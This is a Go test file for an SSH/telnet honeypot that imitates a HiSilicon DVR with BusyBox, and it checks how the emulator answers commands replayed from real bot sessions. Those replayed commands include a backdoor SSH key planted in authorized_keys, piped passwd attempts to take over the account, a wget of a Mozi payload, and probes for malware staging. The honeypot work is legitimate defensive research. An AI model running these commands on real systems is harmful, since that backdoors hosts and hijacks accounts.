package hisilicon

import (
	"bytes"
	"context"
	"debug/elf"
	"encoding/binary"
	"io"
	"strconv"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env/busybox"
	"github.com/tstromberg/confuSSHion/pkg/shell"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

type nopTTY struct{}

func (nopTTY) ReadLine() (string, error)           { return "", io.EOF }
func (nopTTY) ReadPassword(string) (string, error) { return "", io.EOF }
func (nopTTY) SetPrompt(string)                    {}

func TestHiSiliconDVRPersona(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	info := e.Info()
	if info.Name != "hisilicon-dvr" || info.Arch != "armv7l" || info.Telnet == nil {
		t.Fatalf("unexpected Info: %+v", info)
	}
	if !strings.Contains(info.Telnet.Banner, "Welcome to HiLinux") {
		t.Errorf("Telnet.Banner = %q, want Welcome to HiLinux", info.Telnet.Banner)
	}

	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "admin", Group: "root"}
	var out, errBuf bytes.Buffer
	sh := shell.New(fsys, 600, "/root", e.InitialEnv("admin"))
	sh.Cmds = e.Commands()
	sh.Stdout = &out
	sh.Stderr = &errBuf
	sh.Unknown = func(_ context.Context, p *shell.Proc) int {
		t.Errorf("unexpected LLM fallback for %q (args=%v)", p.Path, p.Args)
		return 127
	}

	cases := []struct {
		cmd  string
		want string
	}{
		{"uname -a", "Linux hi3520d 3.0.8 #12 Thu Apr 12 10:12:41 CST 2018 armv7l GNU/Linux"},
		{"uname -m", "armv7l"},
		{"cat /proc/cpuinfo", "hi3520d"},
		{"cat /proc/self/maps", "libuClibc-0.9.32.1.so"},
		{"cat /sys/block/sda/device/model", "ST1000VX005-2EZ1"},
		{"cat /proc/media-mem", "VI_VB_POOL"},
		{"cat /proc/umap/sys", "Hi3520D_MPP_V1.0.5.0"},
		{"cat /proc/umap/venc", "H264"},
		{"cat /proc/mtd", "rootfs"},
		{"cat /proc/mounts", "tmpfs /tmp tmpfs rw"},
		{"cat /mnt/mtd/Config/General", "HI3520D-8CH"},
		{"lsmod", "hi3520D_h264e"},
		{"dmesg", "ST1000VX005"},
		{"ps", "/usr/bin/Sofia"},
		{"top", "Load average"},
		{"netstat -tlnp", "34567"},
		{"ifconfig", "192.168.1.10"},
		{"df", "/mnt/hdd0"},
		{"mount", "jffs2"},
		{"free", "65536"},
		{"busybox", "BusyBox v1.20.2"},
		{"busybox --list", "telnetd"},
		{"id", "uid=0(admin)"},
		{"ping -c 1 127.0.0.1", "0% packet loss"},
		{"which sh", "/bin/sh"},
		{"true </dev/null; echo leak >/dev/null; cat /dev/null | wc -c; echo ok", "0\nok\n"},
	}
	for _, tc := range cases {
		out.Reset()
		errBuf.Reset()
		code := sh.RunCommand(t.Context(), tc.cmd)
		if code != 0 || errBuf.String() != "" || !strings.Contains(out.String(), tc.want) {
			t.Errorf("%q => code=%d out=%q err=%q, want substring %q", tc.cmd, code, out.String(), errBuf.String(), tc.want)
		}
	}

	// Verify the BusyBox applet probe from bots.atomdrift.org/s/fc9b6b0a0d4d-7689:
	// /bin/busybox HISILICON must return exit 127 with "HISILICON: applet not found".
	out.Reset()
	errBuf.Reset()
	code := sh.RunCommand(t.Context(), "/bin/busybox HISILICON")
	if code != 127 || !strings.Contains(errBuf.String(), "HISILICON: applet not found") {
		t.Errorf("/bin/busybox HISILICON => code=%d err=%q, want 127 + applet not found", code, errBuf.String())
	}

	// Minimal DVR firmware does not ship traceroute.
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "traceroute 127.0.0.1"); code != 127 || !strings.Contains(errBuf.String(), "not found") {
		t.Errorf("hisilicon traceroute => code=%d err=%q, want 127 + not found", code, errBuf.String())
	}

	// Verify Stage 2 loader checks:
	// 1) /bin/busybox dd bs=52 count=1 if=/bin/echo returns a valid 52-byte 32-bit LE ARM ELF header.
	out.Reset()
	errBuf.Reset()
	if ddCode := sh.RunCommand(t.Context(), "/bin/busybox dd bs=52 count=1 if=/bin/echo"); ddCode != 0 {
		t.Fatalf("/bin/busybox dd => code=%d err=%q", ddCode, errBuf.String())
	}
	hdr := out.Bytes()
	if len(hdr) != 52 || string(hdr[:4]) != "\x7fELF" {
		t.Fatalf("dd ELF header len=%d magic=%x, want 52-byte ELF", len(hdr), hdr[:min(4, len(hdr))])
	}
	if hdr[4] != byte(elf.ELFCLASS32) || hdr[5] != byte(elf.ELFDATA2LSB) ||
		elf.Machine(binary.LittleEndian.Uint16(hdr[18:20])) != elf.EM_ARM ||
		binary.LittleEndian.Uint32(hdr[20:24]) != uint32(elf.EV_CURRENT) ||
		binary.LittleEndian.Uint32(hdr[36:40]) != 0x05000000 ||
		binary.LittleEndian.Uint16(hdr[40:42]) != 52 {
		t.Errorf("dd ELF header fields mismatch: class=%d data=%d machine=%d ver=%d flags=0x%x ehsize=%d",
			hdr[4], hdr[5], binary.LittleEndian.Uint16(hdr[18:20]),
			binary.LittleEndian.Uint32(hdr[20:24]), binary.LittleEndian.Uint32(hdr[36:40]),
			binary.LittleEndian.Uint16(hdr[40:42]))
	}

	// 2) Writable /tmp probe with hex-escaped echo and copy/chmod staging.
	out.Reset()
	errBuf.Reset()
	stageCmd := `cd /tmp && /bin/busybox echo -ne '\x6b\x61\x6d\x69/dev' > .probe && /bin/busybox cat .probe && /bin/busybox rm .probe && /bin/busybox cp /bin/echo /tmp/stage && /bin/busybox chmod 777 /tmp/stage`
	if stCode := sh.RunCommand(t.Context(), stageCmd); stCode != 0 || errBuf.String() != "" || out.String() != "kami/dev" {
		t.Errorf("stage probe => code=%d out=%q err=%q, want 0 + %q", stCode, out.String(), errBuf.String(), "kami/dev")
	}

	// Single-core UP kernel must not advertise SMP and idle time must not exceed uptime.
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /proc/version"); code != 0 || strings.Contains(out.String(), "SMP") {
		t.Errorf("cat /proc/version => code=%d out=%q, want UP kernel without SMP", code, out.String())
	}
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /proc/uptime"); code != 0 {
		t.Fatalf("cat /proc/uptime => code=%d err=%q", code, errBuf.String())
	}
	if fields := strings.Fields(out.String()); len(fields) != 2 {
		t.Fatalf("cat /proc/uptime => %q, want 2 fields", out.String())
	} else {
		up, err1 := strconv.ParseFloat(fields[0], 64)
		idle, err2 := strconv.ParseFloat(fields[1], 64)
		if err1 != nil || err2 != nil || idle <= 0 || idle > up {
			t.Errorf("/proc/uptime = %q (up=%v idle=%v), want 0 < idle <= up for 1-core CPU", out.String(), up, idle)
		}
	}

	// Verify 32-bit little-endian ARM ELF passes CheckELF while MIPS and x86_64 fail.
	armELF := busybox.ELFHeader(elf.ELFCLASS32, elf.ELFDATA2LSB, elf.EM_ARM)
	if msg := e.CheckELF(armELF, "./bot.arm"); msg != "" {
		t.Errorf("valid ARM ELF rejected: %q", msg)
	}
	mipsELF := busybox.ELFHeader(elf.ELFCLASS32, elf.ELFDATA2MSB, elf.EM_MIPS)
	if msg := e.CheckELF(mipsELF, "./bot.mips"); !strings.Contains(msg, "Exec format error") {
		t.Errorf("MIPS ELF error = %q, want Exec format error", msg)
	}

	// BusyBox chmod and wget must not leak Solaris chmod or GNU wget phrasing.
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "chmod 777 /tmp/nonexistent_mozi"); code != 1 {
		t.Errorf("chmod missing => code=%d, want 1", code)
	}
	if strings.Contains(errBuf.String(), "WARNING: can't change") || !strings.Contains(errBuf.String(), "chmod: /tmp/nonexistent_mozi: No such file or directory") {
		t.Errorf("chmod stderr = %q, want BusyBox format", errBuf.String())
	}

	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "wget http://198.51.100.7:8080/Mozi.a"); code != 1 {
		t.Errorf("wget offline => code=%d, want 1", code)
	}
	if strings.Contains(errBuf.String(), "Resolving ") || !strings.Contains(errBuf.String(), "wget: can't connect to remote host") {
		t.Errorf("wget stderr = %q, want BusyBox format", errBuf.String())
	}

	// BusyBox 1.20.2 cat and free fidelity:
	// - cat missing file uses "cat: can't open '<path>': No such file or directory"
	// - free rejects -m with BusyBox usage error (unit flags arrived in later BusyBox).
	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "cat /etc/os-release"); code != 1 {
		t.Errorf("cat /etc/os-release => code=%d, want 1", code)
	}
	if got := errBuf.String(); !strings.Contains(got, "cat: can't open '/etc/os-release': No such file or directory") {
		t.Errorf("cat stderr = %q, want BusyBox can't open format", got)
	}

	out.Reset()
	errBuf.Reset()
	if code := sh.RunCommand(t.Context(), "free -m"); code != 1 {
		t.Errorf("free -m => code=%d, want 1", code)
	}
	if got := errBuf.String(); !strings.Contains(got, "BusyBox v1.20.2") || !strings.Contains(got, "Usage: free") || strings.Contains(got, "unrecognized option") {
		t.Errorf("free -m stderr = %q, want BusyBox 1.20.2 usage error without unrecognized option line", got)
	}
}

// TestSessionAudit8f0e311d96b6 replays the 18 commands from
// bots.atomdrift.org/s/8f0e311d96b6-8a07.json and asserts HiSilicon Hi3520D /
// BusyBox v1.20.2 simulation fidelity.
func TestSessionAudit8f0e311d96b6(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	ov := vfs.NewOverlay(nil)
	var changedUser, changedPass string
	ov.SetOnPasswordChange(func(user, pw string) {
		changedUser, changedPass = user, pw
	})
	ov.SetPasswordCheck(func(user, pw string) (bool, bool) {
		if user != "update" {
			return false, false
		}
		if changedPass != "" {
			return pw == changedPass, true
		}
		return pw == "123", true
	})

	// Provision the session's account as holodeck does, past the read-only root.
	rootFS := &vfs.FS{Base: e.Base, Over: ov, User: "root", Group: "root", System: true}
	rawPasswd, err := rootFS.ReadFile("/etc/passwd")
	if err != nil {
		t.Fatalf("read /etc/passwd: %v", err)
	}
	if err := rootFS.WriteFile("/etc/passwd", append(rawPasswd, []byte("update:x:1842:1842:update:/tmp:/bin/sh\n")...), 0o644, false); err != nil {
		t.Fatalf("write /etc/passwd: %v", err)
	}

	fsys := &vfs.FS{Base: e.Base, Over: ov, User: "update", Group: "update"}
	run := func(cmd string) (code int, stdout, stderr string) {
		t.Helper()
		initEnv := e.InitialEnv("update")
		initEnv["SSH_CLIENT"] = "165.154.22.180 54321 22"
		var out, errBuf bytes.Buffer
		sh := shell.New(fsys, 1200, "/tmp", initEnv)
		sh.Cmds = e.Commands()
		sh.Stdout = &out
		sh.Stderr = &errBuf
		sh.Unknown = func(_ context.Context, p *shell.Proc) int {
			t.Errorf("unexpected LLM fallback for %q (args=%v)", p.Path, p.Args)
			return 127
		}
		code = sh.RunCommand(t.Context(), cmd)
		return code, out.String(), errBuf.String()
	}

	// 1. chattr/lockr missing.
	code, out, errOut := run(`cd ~; chattr -ia .ssh; lockr -ia .ssh`)
	if code != 127 || out != "" || errOut != "sh: chattr: not found\nsh: lockr: not found\n" {
		t.Errorf("cmd 1 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 2. Plant authorized_keys.
	code, out, errOut = run(`cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEAtest mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~`)
	if code != 0 || out != "" || errOut != "" {
		t.Errorf("cmd 2 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 3, 6, 12. ARMv7 Linux 3.0.8 /proc/cpuinfo has no "model name" line.
	for _, cmd := range []string{
		`cat /proc/cpuinfo | grep name | wc -l`,
		`cat /proc/cpuinfo | grep model | grep name | wc -l`,
	} {
		code, out, errOut = run(cmd)
		if code != 0 || out != "0\n" || errOut != "" {
			t.Errorf("%q => code=%d out=%q err=%q", cmd, code, out, errOut)
		}
	}
	code, out, errOut = run(`cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6,$7,$8,$9;}'`)
	if code != 0 || out != "" || errOut != "" {
		t.Errorf("cmd 6 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 4. Piped passwd with missing bash stage refuses to rewrite read-only /etc/passwd and reports bash not found.
	code, out, errOut = run(`echo -e "123\nJ4kofLTh8NC4\nJ4kofLTh8NC4"|passwd|bash`)
	if code != 127 || out != "" ||
		!strings.Contains(errOut, "passwd: can't create '/etc/passwd+': Read-only file system\n") ||
		!strings.Contains(errOut, "passwd: can't update password file /etc/passwd\n") ||
		!strings.Contains(errOut, "sh: bash: not found\n") {
		t.Errorf("cmd 4 => code=%d out=%q err=%q", code, out, errOut)
	}
	if changedUser != "" || changedPass != "" {
		t.Errorf("cmd 4 password hook = (%q, %q), want unchanged on read-only squashfs root", changedUser, changedPass)
	}

	// 5. echo without -e sends literal \n -> BusyBox passwd prompts without trailing space and rejects.
	code, out, errOut = run(`echo "123\nJ4kofLTh8NC4\nJ4kofLTh8NC4\n"|passwd`)
	if code != 1 || out != "Changing password for update\nOld password:\nIncorrect password\n" ||
		errOut != "passwd: password for update is unchanged\n" {
		t.Errorf("cmd 5 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 7. BusyBox 1.20.2 free rejects -m on stderr, so grep | awk receives empty stdin.
	code, out, errOut = run(`free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'`)
	if code != 0 || out != "" || !strings.Contains(errOut, "Usage: free") {
		t.Errorf("cmd 7 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 8. ls -lh $(which ls) uses BusyBox fixed-width columns and 2018 firmware build date.
	code, out, errOut = run(`ls -lh $(which ls)`)
	wantLs := "lrwxrwxrwx    1 root     root             7 Apr 12  2018 /bin/ls -> busybox\n"
	if code != 0 || errOut != "" || out != wantLs {
		t.Errorf("cmd 8 => code=%d out=%q err=%q, want %q", code, out, errOut, wantLs)
	}

	// 9. BusyBox v1.20.2 does not have a `w` applet; non-PTY `who` prints nothing.
	code, out, errOut = run(`w`)
	if code != 127 || out != "" || errOut != "sh: w: not found\n" {
		t.Errorf("cmd 9 (w) => code=%d out=%q err=%q", code, out, errOut)
	}
	code, out, errOut = run(`who`)
	if code != 0 || out != "" || errOut != "" {
		t.Errorf("non-PTY who => code=%d out=%q err=%q", code, out, errOut)
	}
	var whoOut, whoErr bytes.Buffer
	initEnv := e.InitialEnv("update")
	initEnv["SSH_CLIENT"] = "165.154.22.180 54321 22"
	ttySh := shell.New(fsys, 1200, "/tmp", initEnv)
	ttySh.TTY = nopTTY{}
	ttySh.Cmds = e.Commands()
	ttySh.Stdout = &whoOut
	ttySh.Stderr = &whoErr
	ttySh.Run(t.Context(), "who")
	if ttySh.Status != 0 || whoErr.String() != "" ||
		!strings.Contains(whoOut.String(), "pts/0") || !strings.Contains(whoOut.String(), "165.154.22.180") {
		t.Errorf("interactive who => code=%d out=%q err=%q", ttySh.Status, whoOut.String(), whoErr.String())
	}

	// 10, 17. crontab and lscpu are absent.
	code, out, errOut = run(`crontab -l`)
	if code != 127 || out != "" || errOut != "sh: crontab: not found\n" {
		t.Errorf("cmd 10 => code=%d out=%q err=%q", code, out, errOut)
	}
	code, out, errOut = run(`lscpu | grep Model`)
	if code != 1 || out != "" || errOut != "sh: lscpu: not found\n" {
		t.Errorf("cmd 17 => code=%d out=%q err=%q", code, out, errOut)
	}

	// 11, 14, 15, 16. uname variants and whoami.
	for _, tc := range []struct{ cmd, want string }{
		{"uname -m", "armv7l\n"},
		{"uname", "Linux\n"},
		{"uname -a", "Linux hi3520d 3.0.8 #12 Thu Apr 12 10:12:41 CST 2018 armv7l GNU/Linux\n"},
		{"whoami", "update\n"},
	} {
		code, out, errOut = run(tc.cmd)
		if code != 0 || errOut != "" || out != tc.want {
			t.Errorf("%q => code=%d out=%q err=%q, want %q", tc.cmd, code, out, errOut, tc.want)
		}
	}

	// 13. top displays all 26 processes (kernel threads + daemons + forked dropbear + exec-replaced top)
	// matching 1/26 1201, sorted by %CPU descending (Sofia first), with no bogus -sh row.
	code, out, errOut = run(`top`)
	sofiaIdx := strings.Index(out, "16% /usr/bin/Sofia\n")
	initIdx := strings.Index(out, " 0% init\n")
	if code != 0 || errOut != "" ||
		!strings.Contains(out, "Load average: ") ||
		!strings.Contains(out, " 1/26 1201\n") ||
		sofiaIdx < 0 || initIdx < 0 || sofiaIdx > initIdx ||
		!strings.Contains(out, "    2     0 root     SW       0   0%   0% [kthreadd]\n") ||
		!strings.Contains(out, " 1199   224 root     S     1480   2%   0% /usr/sbin/dropbear -p 22\n") ||
		!strings.Contains(out, " 1201  1199 update   R     1380   2%   0% top\n") ||
		strings.Contains(out, "-sh") {
		t.Errorf("cmd 13 (top) => code=%d err=%q out:\n%s", code, errOut, out)
	}

	// 18. df -h outputs human-readable sizes so awk 'FNR == 2 {print $2;}' prints 4.0M.
	code, out, errOut = run(`df -h | head -n 2 | awk 'FNR == 2 {print $2;}'`)
	if code != 0 || errOut != "" || out != "4.0M\n" {
		t.Errorf("cmd 18 (df -h) => code=%d out=%q err=%q, want 4.0M\\n", code, out, errOut)
	}
	code, out, errOut = run(`df -h /mnt/hdd0`)
	if code != 0 || errOut != "" || !strings.Contains(out, "916.9G") || strings.Contains(out, "/dev/root") {
		t.Errorf("df -h /mnt/hdd0 => code=%d out=%q err=%q", code, out, errOut)
	}
}

// TestReadOnlyRoot checks that the firmware's squashfs root refuses changes,
// as its mount table says, with BusyBox ash's wording, while the filesystems
// mounted read-write, and devices, take them.
func TestReadOnlyRoot(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatal(err)
	}
	usr, _ := e.LookupPersonaUser("root")
	fsys := &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "root", Group: usr.Group}
	for _, tc := range []struct {
		cmd, want string
		code      int
	}{
		{"echo a > /etc/.f", "sh: can't create /etc/.f: Read-only file system\n", 1},
		{"echo a >> /etc/passwd", "sh: can't create /etc/passwd: Read-only file system\n", 1},
		{"echo a > /var/.f", "sh: can't create /var/.f: Read-only file system\n", 1},
		{"echo a > /dev/.f", "sh: can't create /dev/.f: Read-only file system\n", 1},
		{"echo a > /boot/.f", "sh: can't create /boot/.f: nonexistent directory\n", 1},
		{"echo a > /dev/null && echo ok", "ok\n", 0},
		{"echo a > /tmp/.f && cat /tmp/.f", "a\n", 0},
		{"echo a > /mnt/mtd/.f && cat /mnt/mtd/.f", "a\n", 0},
		{"chmod 777 /etc/passwd", "chmod: /etc/passwd: Read-only file system\n", 1},
		{"[ -w /etc/passwd ]", "", 1},
		{"[ -w /dev/null ]", "", 0},
		{"[ -w /tmp ]", "", 0},
	} {
		sh := shell.New(fsys, 100, "/root", e.InitialEnv("root"))
		sh.Cmds = e.Commands()
		sh.BusyBox = e.BusyBoxVersion()
		var out bytes.Buffer
		sh.Stdout, sh.Stderr = &out, &out
		if code := sh.RunCommand(t.Context(), tc.cmd); code != tc.code || out.String() != tc.want {
			t.Errorf("%q => %d %q, want %d %q", tc.cmd, code, out.String(), tc.code, tc.want)
		}
	}
	// Provisioning an account is the system's own write, which still lands.
	sys := &vfs.FS{Base: e.Base, Over: fsys.Over, User: "root", Group: "root", System: true}
	if err := sys.WriteFile("/etc/passwd", []byte("root:x:0:0::/root:/bin/sh\n"), 0o644, true); err != nil {
		t.Errorf("system write to /etc/passwd: %v", err)
	}
}

// TestSessionAudit4cd3c85a37fc verifies the fixes from auditing
// bots.atomdrift.org/s/4cd3c85a37fc-3ea7.json (user "azureuser"):
//   - BusyBox top/ps truncate 9-char usernames to 8 columns ("azureuse")
//   - top sorts by %CPU descending, includes Linux 3.0.8 kernel threads
//     matching /proc/loadavg (1/26), forks a per-connection dropbear child,
//     and avoids showing "-sh" on non-interactive SSH exec
//   - BusyBox 1.20.2 free -m prints Usage without "unrecognized option: m"
//   - passwd refuses to rewrite read-only /etc/passwd on squashfs root
func TestSessionAudit4cd3c85a37fc(t *testing.T) {
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New(): %v", err)
	}
	ov := vfs.NewOverlay(nil)
	var changed bool
	ov.SetOnPasswordChange(func(string, string) { changed = true })
	ov.SetPasswordCheck(func(user, pw string) (bool, bool) {
		return user == "azureuser" && pw == "password", true
	})
	rootFS := &vfs.FS{Base: e.Base, Over: ov, User: "root", Group: "root", System: true}
	rawPasswd, err := rootFS.ReadFile("/etc/passwd")
	if err != nil {
		t.Fatalf("read /etc/passwd: %v", err)
	}
	if err := rootFS.WriteFile("/etc/passwd", append(rawPasswd, []byte("azureuser:$1$9kLmN2pQ$r4S8tU2vW6xY0zA3bC7dE1:1500:1500:azureuser:/tmp:/bin/sh\n")...), 0o644, false); err != nil {
		t.Fatalf("write /etc/passwd: %v", err)
	}

	fsys := &vfs.FS{Base: e.Base, Over: ov, User: "azureuser", Group: "azureuser"}
	run := func(cmd string) (int, string, string) {
		t.Helper()
		initEnv := e.InitialEnv("azureuser")
		initEnv["SSH_CLIENT"] = "59.36.254.224 54321 22"
		var out, errBuf bytes.Buffer
		sh := shell.New(fsys, 4096, "/tmp", initEnv)
		sh.Cmds = e.Commands()
		sh.BusyBox = e.BusyBoxVersion()
		sh.Stdout = &out
		sh.Stderr = &errBuf
		return sh.RunCommand(t.Context(), cmd), out.String(), errBuf.String()
	}

	// Event 4: read-only rootfs stops passwd before changing the password.
	code, _, errOut := run(`echo -e "password\niK9Hypo4Qzei\niK9Hypo4Qzei"|passwd|bash`)
	if code != 127 || changed ||
		!strings.Contains(errOut, "passwd: can't create '/etc/passwd+': Read-only file system\n") ||
		!strings.Contains(errOut, "sh: bash: not found\n") {
		t.Errorf("event 4 => code=%d changed=%v err=%q", code, changed, errOut)
	}

	// Event 5: echo without -e still fails at Old password check.
	code, out, errOut := run(`echo "password\niK9Hypo4Qzei\niK9Hypo4Qzei\n"|passwd`)
	if code != 1 || out != "Changing password for azureuser\nOld password:\nIncorrect password\n" ||
		errOut != "passwd: password for azureuser is unchanged\n" {
		t.Errorf("event 5 => code=%d out=%q err=%q", code, out, errOut)
	}

	// Event 7: BusyBox 1.20.2 free -m prints usage directly without "unrecognized option".
	code, out, errOut = run(`free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'`)
	if code != 0 || out != "" || strings.Contains(errOut, "unrecognized option") ||
		!strings.Contains(errOut, "BusyBox v1.20.2 (2018-04-12 10:15:32 CST) multi-call binary.\n\nUsage: free\n") {
		t.Errorf("event 7 => code=%d out=%q err=%q", code, out, errOut)
	}

	// Event 13: top aligns 8-char username "azureuse", sorts %CPU desc, shows forked dropbear,
	// omits "-sh" on simple exec, and agrees with /proc/loadavg task count (1/26).
	code, out, errOut = run(`top`)
	if code != 0 || errOut != "" {
		t.Fatalf("event 13 top => code=%d err=%q", code, errOut)
	}
	if strings.Contains(out, "azureuser") {
		t.Errorf("top must truncate 9-char username to 8 chars:\n%s", out)
	}
	if !strings.Contains(out, " 4095   224 root     S     1480   2%   0% /usr/sbin/dropbear -p 22\n") ||
		!strings.Contains(out, " 4097  4095 azureuse R     1380   2%   0% top\n") ||
		!strings.Contains(out, " 1/26 4097\n") ||
		strings.Contains(out, "-sh") {
		t.Errorf("event 13 top process tree / alignment mismatch:\n%s", out)
	}
	if strings.Index(out, "/usr/bin/Sofia") > strings.Index(out, "/usr/sbin/dvrHelper") ||
		strings.Index(out, "/usr/sbin/dvrHelper") > strings.Index(out, " init\n") {
		t.Errorf("event 13 top not sorted by %%CPU descending:\n%s", out)
	}

	// Compound non-interactive exec keeps the shell as "sh -c ..." rather than "-sh".
	code, out, errOut = run(`true; ps`)
	if code != 0 || errOut != "" ||
		!strings.Contains(out, " 4096 azureuse  1412 S    sh -c true; ps\n") ||
		strings.Contains(out, "-sh") {
		t.Errorf("compound exec ps => code=%d err=%q out:\n%s", code, errOut, out)
	}

	// Interactive TTY session shows "-sh" under the forked dropbear child.
	initEnv := e.InitialEnv("azureuser")
	initEnv["SSH_CLIENT"] = "59.36.254.224 54321 22"
	var ttyOut, ttyErr bytes.Buffer
	ttySh := shell.New(fsys, 4096, "/tmp", initEnv)
	ttySh.TTY = nopTTY{}
	ttySh.Cmds = e.Commands()
	ttySh.Stdout = &ttyOut
	ttySh.Stderr = &ttyErr
	ttySh.Run(t.Context(), "top -bn1")
	if ttySh.Status != 0 || ttyErr.Len() != 0 ||
		!strings.Contains(ttyOut.String(), " 4096  4095 azureuse S     1412   2%   0% -sh\n") {
		t.Errorf("interactive top => code=%d err=%q out:\n%s", ttySh.Status, ttyErr.String(), ttyOut.String())
	}
}
